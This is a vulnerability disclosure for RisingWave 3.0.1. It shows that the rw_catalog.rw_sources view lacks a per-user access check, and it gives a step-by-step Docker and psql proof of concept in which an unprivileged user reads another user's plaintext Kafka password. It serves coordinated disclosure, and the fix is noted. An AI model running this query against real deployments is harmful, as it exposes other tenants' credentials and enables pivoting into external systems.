https://github.com/risingwavelabs/risingwave/

# Finding: Missing per-row ACL check in rw_catalog.rw_sources discloses source connector credentials to any authenticated user

### Affected versions: 3.0.1

### Summary

Any authenticated SQL user, including one with zero grants on any object, can read the full
connector configuration of every source in the current database by querying the built-in system
view `rw_catalog.rw_sources`. This includes the `connector_props` column, which contains
plaintext connection credentials (Kafka SASL passwords, S3/CDC-style secrets, etc.) for sources
created and owned by other users. The equivalent view for sinks, `rw_catalog.rw_sinks`, correctly
filters rows by the querying user's privileges; the source view does not, because it uses a
different, unfiltered catalog iterator.

### Details

RisingWave exposes catalog metadata for sources and sinks through built-in `rw_catalog` system
views, implemented as Rust functions decorated with `#[system_catalog(table, ...)]`.

`src/frontend/src/catalog/system_catalog/rw_catalog/rw_sinks.rs`, `read_rw_sinks_info()` (around
line 52-64), correctly resolves the requesting user and filters the sinks it returns:

    let current_user = user_reader
        .get_user_by_name(&reader.auth_context.user_name)
        .expect("user not found");
    ...
    schema.iter_sink_with_acl(current_user).map(|sink| { ... })

`iter_sink_with_acl()` (`src/frontend/src/catalog/schema_catalog.rs`, around line 724) filters
using `has_access_to_object()`, which requires the caller to be the owner or to hold SELECT,
EXECUTE, or USAGE on the object.

The sibling file `src/frontend/src/catalog/system_catalog/rw_catalog/rw_sources.rs`,
`read_rw_sources_info()` (line 54), never looks up the requesting user at all, and iterates
sources with the unfiltered accessor at line 63:

    schema.iter_source().map(|source| {
        ...
        connector_props: serialize_props_with_secret(
            &catalog_reader,
            &reader.auth_context.database,
            source.with_properties.clone(),
        )
        .into(),
        ...
    })

`iter_source()` (`schema_catalog.rs`, line 707) returns every source in the schema with no ACL
check, even though the correctly-filtered counterpart `iter_source_with_acl()` (line 711) already
exists in the same file and is used elsewhere in the codebase for the exact same purpose:
`rw_columns.rs` line 160, `rw_relation_info.rs` lines 71 and 189, and `handle_show_create_object` /
`SHOW SOURCES` in `show.rs` line 590. `rw_sources.rs` is the only caller in the catalog layer that
uses the unfiltered iterator while also serializing connector secrets.

`serialize_props_with_secret()` (same file, bottom) writes every plaintext WITH-clause property
verbatim into the `connector_props` JSONB column; only properties created via `... = secret
<name>` are redacted to a secret name. Any credential supplied as a literal string at `CREATE
SOURCE` time (the common case for Kafka SASL passwords, HTTP auth tokens, etc., since using the
SECRET object is optional) is stored and returned as cleartext.

By contrast, `SHOW SOURCES` and `SHOW CREATE SOURCE <name>` are both correctly gated: they use
`iter_source_with_acl()` / `has_access_to_object()` and return "source not found" for an object a
user has no visibility into. `rw_catalog.rw_sources` bypasses that gate entirely, giving an
unprivileged, unrelated user read access to every other tenant's source connector secrets in the
database via a plain `SELECT`.

### PoC

Prerequisites: RisingWave v3.0.1 (official Docker image), any real or reachable Kafka broker
(needed only so `CREATE SOURCE` succeeds; the bug does not depend on Kafka specifically -- any
connector type whose credentials are supplied as literal WITH-clause properties is affected).

1. Bring up RisingWave and a Kafka broker on the same Docker network:

    docker network create rwnet
    docker run -d --name rw_test --network rwnet -p 4566:4566 risingwavelabs/risingwave:v3.0.1 playground
    docker run -d --name rw_kafka --network rwnet -p 9092:9092 \
      -e KAFKA_NODE_ID=1 -e KAFKA_PROCESS_ROLES=broker,controller \
      -e KAFKA_LISTENERS=PLAINTEXT://:9092,CONTROLLER://:9093 \
      -e KAFKA_ADVERTISED_LISTENERS=PLAINTEXT://rw_kafka:9092 \
      -e KAFKA_CONTROLLER_LISTENER_NAMES=CONTROLLER \
      -e KAFKA_CONTROLLER_QUORUM_VOTERS=1@rw_kafka:9093 \
      -e KAFKA_LISTENER_SECURITY_PROTOCOL_MAP=CONTROLLER:PLAINTEXT,PLAINTEXT:PLAINTEXT \
      -e CLUSTER_ID=MkU3OEVBNTcwNTJENDM2Qk -e KAFKA_OFFSETS_TOPIC_REPLICATION_FACTOR=1 \
      apache/kafka:3.7.0
    docker exec rw_kafka /opt/kafka/bin/kafka-topics.sh --create --topic sensitive-topic \
      --bootstrap-server localhost:9092 --partitions 1 --replication-factor 1

2. Create two SQL users: an owner who creates a source with an inline credential, and a second
   account with no grants of any kind:

    psql -h 127.0.0.1 -p 4566 -d dev -U root -c \
      "CREATE USER owneruser WITH PASSWORD 'OwnerPass123' CREATEDB;
       CREATE USER lowpriv WITH PASSWORD 'LowPass123';
       GRANT CREATE ON SCHEMA public TO owneruser;"

3. As `owneruser`, create a Kafka source with a plaintext SASL password:

    PGPASSWORD='OwnerPass123' psql -h 127.0.0.1 -p 4566 -d dev -U owneruser <<'SQL'
    SET RW_IMPLICIT_FLUSH TO true;
    CREATE SOURCE secret_kafka_src (id INT, val VARCHAR)
    WITH (
      connector = 'kafka',
      topic = 'sensitive-topic',
      properties.bootstrap.server = 'rw_kafka:9092',
      properties.security.protocol = 'PLAINTEXT',
      properties.sasl.mechanism = 'PLAIN',
      properties.sasl.username = 'svc_rw_prod',
      properties.sasl.password = 'S3cretKafkaPass!2026'
    ) FORMAT PLAIN ENCODE JSON;
    SQL

4. As `lowpriv` (no grants on `secret_kafka_src`, not the owner, not superuser), confirm the
   normal SQL surface is correctly gated:

    PGPASSWORD='LowPass123' psql -h 127.0.0.1 -p 4566 -d dev -U lowpriv -c "SHOW SOURCES;"
    -- 0 rows

    PGPASSWORD='LowPass123' psql -h 127.0.0.1 -p 4566 -d dev -U lowpriv -c \
      "SHOW CREATE SOURCE secret_kafka_src;"
    -- ERROR: source not found: secret_kafka_src

5. As the same `lowpriv` user, query the system catalog view instead:

    PGPASSWORD='LowPass123' psql -h 127.0.0.1 -p 4566 -d dev -U lowpriv -c \
      "SELECT id, name, owner, connector, connector_props FROM rw_catalog.rw_sources;"

    Result (returned to `lowpriv`, who holds no privilege on this object):

     id |       name       | owner | connector |  connector_props (abridged)
    ----+------------------+-------+-----------+-------------------------------------------------
     10 | secret_kafka_src |     4 | KAFKA     | {"properties.sasl.password":
                                                    {"type":"plaintext","value":"S3cretKafkaPass!2026"},
                                                  "properties.sasl.username":
                                                    {"type":"plaintext","value":"svc_rw_prod"},
                                                  "properties.bootstrap.server":
                                                    {"type":"plaintext","value":"rw_kafka:9092"}, ...}

6. Control test confirming the sink path is correctly gated (isolating the bug to sources): as
   `owneruser`, create an equivalent sink with its own plaintext credential, then query
   `rw_catalog.rw_sinks` as `lowpriv`:

    PGPASSWORD='OwnerPass123' psql -h 127.0.0.1 -p 4566 -d dev -U owneruser <<'SQL'
    SET RW_IMPLICIT_FLUSH TO true;
    CREATE TABLE secret_sink_src (id INT, val VARCHAR);
    CREATE SINK secret_kafka_sink FROM secret_sink_src
    WITH (
      connector = 'kafka',
      properties.bootstrap.server = 'rw_kafka:9092',
      topic = 'sink-topic',
      properties.security.protocol = 'PLAINTEXT',
      properties.sasl.mechanism = 'PLAIN',
      properties.sasl.username = 'svc_rw_sink',
      properties.sasl.password = 'S3cretSinkPass!2026',
      type = 'append-only'
    ) FORMAT PLAIN ENCODE JSON (force_append_only = 'true');
    SQL

    PGPASSWORD='LowPass123' psql -h 127.0.0.1 -p 4566 -d dev -U lowpriv -c \
      "SELECT id, name, owner, connector, connector_props FROM rw_catalog.rw_sinks;"
    -- 0 rows (correctly filtered by iter_sink_with_acl)

Live-validated on risingwavelabs/risingwave:v3.0.1 (playground mode, git commit 7f2a49c1, matches
the psql-reported server version "PostgreSQL 13.14.0-RisingWave-3.0.1
(7f2a49c16fe3bd16df25c2c1ff31fd02497ddb7e)").

### Impact

Any authenticated SQL account, including a freshly created login with no grants beyond CONNECT,
can enumerate every source in the current database and read its full connector configuration,
including plaintext credentials for external systems the source connects to (Kafka SASL/PLAIN or
SASL/SCRAM passwords, HTTP/webhook tokens, and any other credential supplied as a literal
WITH-clause value rather than via the SECRET object). Since a production RisingWave deployment
commonly hosts sources for multiple teams or tenants within one database, this allows a
low-privileged internal user to pivot into external Kafka clusters, upstream CDC databases, or
other systems that a completely unrelated team configured, without ever being granted access to
that team's source objects. The equivalent sink-credential system view is correctly protected,
confirming this is a gap specific to the source catalog view rather than an intentional design
choice.

## Disclosure
 - 18 July 2026: private reported via https://github.com/risingwavelabs/risingwave/security/advisories/GHSA-2v46-h79q-cg2g
 - 23 July 2026: fixed via https://github.com/risingwavelabs/risingwave/pull/26403
 - 26 August 2026: followed up on GHSA publishing
 - 29 December 2026: Disclosed

<img width="1015" height="1276" alt="image" src="https://github.com/user-attachments/assets/ab0f3a78-b219-4d0a-abb4-2efbbc9e1f8b" />


